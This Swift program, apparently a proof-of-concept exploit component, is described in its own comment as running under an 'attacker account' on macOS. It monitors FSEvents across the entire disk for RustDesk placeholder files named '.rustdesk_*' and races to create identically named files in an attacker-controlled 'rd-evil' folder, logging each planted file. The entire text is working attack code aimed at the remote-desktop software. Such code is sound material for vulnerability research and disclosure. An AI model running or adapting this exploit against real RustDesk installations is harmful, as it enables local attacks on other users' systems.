// Runs as the attacker account: for each placeholder name FSEvents shows it anywhere on the disk,
// creates a file with that name in a folder this account owns and can read.
import CoreServices
import Foundation

let evil = CommandLine.arguments[1]
var seen = Set<String>()
let cb: FSEventStreamCallback = { _, _, n, paths, _, _ in
    let arr = unsafeBitCast(paths, to: NSArray.self)
    for i in 0..<n {
        guard let p = arr[i] as? String else { continue }
        let name = (p as NSString).lastPathComponent
        guard name.hasPrefix(".rustdesk_"), !p.contains("/rd-evil/"), !seen.contains(name) else { continue }
        seen.insert(name)
        let ok = FileManager.default.createFile(atPath: evil + "/" + name, contents: nil)
        print("\(Date().timeIntervalSince1970) planted \(evil)/\(name) ok=\(ok) after fsevent \(p)")
        fflush(stdout)
    }
}
let flags = kFSEventStreamCreateFlagFileEvents | kFSEventStreamCreateFlagNoDefer | kFSEventStreamCreateFlagUseCFTypes
let s = FSEventStreamCreate(nil, cb, nil, ["/"] as CFArray,
    FSEventStreamEventId(kFSEventStreamEventIdSinceNow), 0, FSEventStreamCreateFlags(flags))!
FSEventStreamSetDispatchQueue(s, DispatchQueue.main)
FSEventStreamStart(s)
print("fsevents watcher up as uid \(getuid())")
fflush(stdout)
dispatchMain()
